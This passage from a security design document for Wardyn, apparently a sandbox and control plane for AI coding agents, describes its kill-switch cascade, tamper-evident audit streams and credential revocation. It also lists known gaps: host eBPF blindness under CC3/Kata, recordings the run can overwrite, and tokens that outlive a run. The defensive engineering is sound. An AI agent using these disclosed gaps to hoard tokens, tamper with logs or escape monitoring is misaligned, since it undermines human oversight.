| Kill-switch cascade (fires on EVERY run stop — kill, completion, failure, idle; BOTH paths win the state CAS FIRST (C002) before touching the runner or revoking anything, then teardown+revoke in opposite internal order — explicit-kill tears down before revoking, a non-kill stop revokes before tearing down — same steps, all fail-loud) | Sandbox teardown + run-token deny-list (identity revocation) + broker credential revoke 🟢 **[shipped]**; SPIRE entry deletion 🟢 **[shipped]** under the experimental `spire` provider. NOTE: the cascade queues each sealed GitHub installation token for hand-back and does not wait for it; one with no sealed copy lasts until it expires; the proxy's stop hands its GitHub CLI tokens back — see residual #7. | Token hoarding past run end |
| Attribution that distinguishes agent from human | ID, AU 🟢 **[shipped]** | Insider hiding behind agent identity |
| Tamper-evident audit export | AU 🟢 **[shipped]**: Postgres log + PTY replay, eBPF/Tetragon ground-truth stream (detection-only; honestly degradable via `/healthz`; CC3/Kata host-blind gap surfaced as `kernel.sensor.bypass`) | In-sandbox log tampering; audit vendor lock-in |
| Fail-closed fleet policy | Audited policy changes (`policy.create/update/delete`) 🟢 **[shipped]**; narrow-only managed settings (`disableBypassPermissionsMode`) 🟢 **[shipped]** for hold runs | Policy disablement before malicious action |

### Crypto agility

- **Algorithms are named in what Wardyn writes**, so a primitive can change without a silent downgrade, and a reader can refuse what it does not know.
  - Audit checkpoints name their algorithm set inside the signed bytes (`wardyn-audit-checkpoint/3`). A hybrid key never validates an Ed25519-only `/2`, and `wardyn audit verify --require-hybrid-from` fails a `/2` written after a `/3`, from the file alone.
  - The Azure key wrap is a versioned envelope (`v1` RSA, `v2` A256KW) with its own signature label, and a build that does not know a version refuses the row.
  - Wardyn's internal listener, each proxy's decision-sink session with `wardyn-runnerd` and a replica's dial to another replica take their key-exchange groups from one helper, and refuse a peer that negotiates none of the hybrid groups, by name. `wardyn-runnerd`'s session to the organisation does not use that helper.
- **What does not move with it:** certificates stay classical, the Azure row binding stays ES256, and an ingress, an opaque CONNECT tunnel and the agent's own TLS stack are outside Wardyn's key exchange.
- A FIPS build cannot sign ML-DSA, because the pinned Go module snapshot has none, so it writes Ed25519-only checkpoints.
- The per-link table, the policy knobs and the FIPS limits are in [POST-QUANTUM.md](../docs/POST-QUANTUM.md).

### No resident secrets

- ID + L2 proxy-side injection + SecretRegistry late-binding + output masking on the
  brokered-upload/audit/proxy-log paths 🟢 **[shipped]**
- (screen recordings and the optional `-out-dir` recording fallback are unmasked, and wardynd's registry is shared through
  Postgres and fails closed — both in [§4.1](#41-output-masking-and-the-paths-it-does-not-cover) —
  - and there is a named, bounded set of resident-secret exceptions:
    [§5.1a](#51a-llm-egress-content-inspection--the-honest-claims-contract) is the complete list)

### The three audit streams, mechanically

```mermaid
flowchart LR
  subgraph sb["Sandbox (untrusted — the agent authors NO audit)"]
    rec["wardyn-rec<br/>PTY recorder"]
  end
  proxy["wardyn-proxy sidecar<br/>outside the sandbox (B2)"]
  host["Host Tetragon sensor"] --> ingest["wardyn-tetragon-ingest<br/>correlate by wardyn.run-id label<br/>POST /api/v1/internal/groundtruth"]
  cp["Control plane<br/>(runs / approvals / broker)"] --> api["wardynd audit ingest"]
  proxy --> api
  rec --> api
  ingest -->|"kernel.* events"| api
  api --> s1[("1 · audit_events<br/>Postgres append-only<br/>UPDATE/DELETE trigger raises")]
  api --> s2[("2 · PTY session replay<br/>masked; the run can overwrite it")]
  api --> s3[("3 · eBPF/Tetragon ground truth<br/>detection, not prevention<br/>CC3/Kata: host eBPF blind -> kernel.sensor.bypass")]
  s1 --> siem[("Audit sinks<br/>syslog / webhook / file / OTLP")]
  s3 --> siem
```

Control-plane events and host-kernel ground truth land append-only in Postgres
keyed on `run_id`, and the audit sinks export them. Session recordings are not
exported; the run can overwrite its own cast, and each upload is a
`recording.upload` row ([Audit tampering](#audit-tampering-by-in-sandbox-actor)).

### The kill-switch cascade, mechanically

The **explicit kill** path (`handleKillRun`) runs this fixed order:

1. **Durable state transition** — compare-and-swap to KILLED from the state just
   read.
   - This runs FIRST (C002): a kill that loses the race touches neither the runner nor a credential.
     - So it can never strip a still-live run's credentials.
     - A loss to a forward transition (e.g. a dispatch PENDING→STARTING) re-reads the run and claims
       it from the state it now holds, a bounded number of times; a loss to an end or another kill 409s.
   - Only the transition that actually WINS KILLED proceeds.
   - An already-KILLED run is the one exception to the terminal guard: re-kill CASes KILLED→KILLED
     (a value no-op) and re-runs the idempotent steps below.
     - So a first kill whose teardown/revoke partially failed can be retried to actually free the
       sandbox/credentials.
2. **Sandbox teardown** — runner `KillSandbox`.
3. **Run-token deny-list** — embedded identity revocation.
4. **Broker credential revoke** — every minted credential for the run: the
   cascade enumerates the run's successful `credential.mint` audit rows UNION
   the approvals whose `minted_jti` was burnt
   ([`internal/broker/pgx.go`](../internal/broker/pgx.go), `mintedCredentialsSQL`).
   - So an AUTO-MINTABLE grant — which creates no approval row at all — and a leased `git_pat`'s
     2nd..Nth mint are covered too.
   - What each row records is an AUDIT join, not an invalidation: see the TTL residual below.

- Any of steps 2-4 failing is audited loudly (one `run.kill` event carrying the aggregate outcome,
  plus a distinct `run.revoke` failure event) instead of reporting containment — NOT fully
  contained, retry the kill.
- Under the experimental `spire` provider, revocation also deletes the run's two SPIRE entries 🟢 **[shipped]**. Its X.509-SVID
  is not revoked and lives out its 10-minute life, so the bearer and the deny-list stay the authority. The kill queues each sealed GitHub
  installation token for hand-back to GitHub; one with no sealed copy lasts until it expires (residual #7). The proxy's stop hands its GitHub CLI tokens back.
- **A run on an offline runner [0.9].** Step 2 waits as a pending action that the runner applies on reconnect, before any relay (`runner_action_pending`). Steps 3–4 run at once, and the Azure DevOps PATs Wardyn created for the run are revoked then. The runner's proxy stops adding API keys and Git broker tokens within 30 minutes of its last contact with the server (residual #77). Wardyn's kill queues each sealed GitHub App token for hand-back at GitHub, which the control plane makes whether or not the runner is connected; one with no sealed copy stays valid there until it expires (residual #7). A person's kill records the waiting stop as `runner_error`; only the lifetime kill records `sandbox_stop: queued`.
- Non-kill stops (completion, failure, idle auto-stop) also win the durable-state compare-and-swap
  *first* — same C002 invariant, a lost CAS never revokes a still-live run.
- But the caller wins it BEFORE calling the shared `finalizeRunTail`, whose internal order is
  audit → revoke → teardown (the REVERSE of explicit kill's teardown-before-revoke), and which
  audits `run.complete`/`run.reconcile` rather than `run.kill`.
- A non-kill stop has no re-kill-style retry lane: a failed teardown/revoke step there is not
  automatically retried today: there is no ticker and no per-run retry lane.
- Remediation is OPERATOR-INVOKED — `POST /api/v1/admin/sandboxes/sweep` (`handleSweepSandboxes`,
  super-admin only, audited `sandbox.sweep.request` with the swept count) drives
  `SweepTerminalSandboxes` across the deployment, tearing down the sandbox of any run that has
  ALREADY ended and whose container outlived it.
- A RUNNING run is skipped outright, so this is orphan cleanup and never termination.
- It stays SUPER rather than `securityOps` because it drives the runner across the whole fleet
  from one call, and the host is one axis the security tier is defined never to reach.
- The orphan case where the run ROW is gone is separately covered at boot by
  `sweepOrphanedSandboxes` ([`internal/api/reconcile.go`](../internal/api/reconcile.go)).
- **Verification note (2026-07-06).** The "egress enforced outside the sandbox" and "env-var proxy bypass defended" rows rest on topology, never an iptables `REDIRECT`/TPROXY rule, which gVisor's netstack could not run.
  - The per-run Docker network is `Internal: true` and the agent joins only it (`runNetworkOptions` in [`internal/runner/docker/run_network_shape.go`](../internal/runner/docker/run_network_shape.go), used by `CreateSandbox`); `HTTP_PROXY`/`HTTPS_PROXY` are a convenience, not the boundary.
  - Under CC2, Docker's embedded resolver is unreachable from the sandbox, so `agentHost.ExtraHosts` gets `wardyn-proxy:<proxy IP>`, a static hosts-file entry, not a NAT rule.
  - `TestCreateSandbox_TopologyPreservesL0` and `TestCreateSandbox_TopologyPreservesL0UnderGVisor` ([`internal/runner/docker/driver_test.go`](../internal/runner/docker/driver_test.go)) pin both shapes.
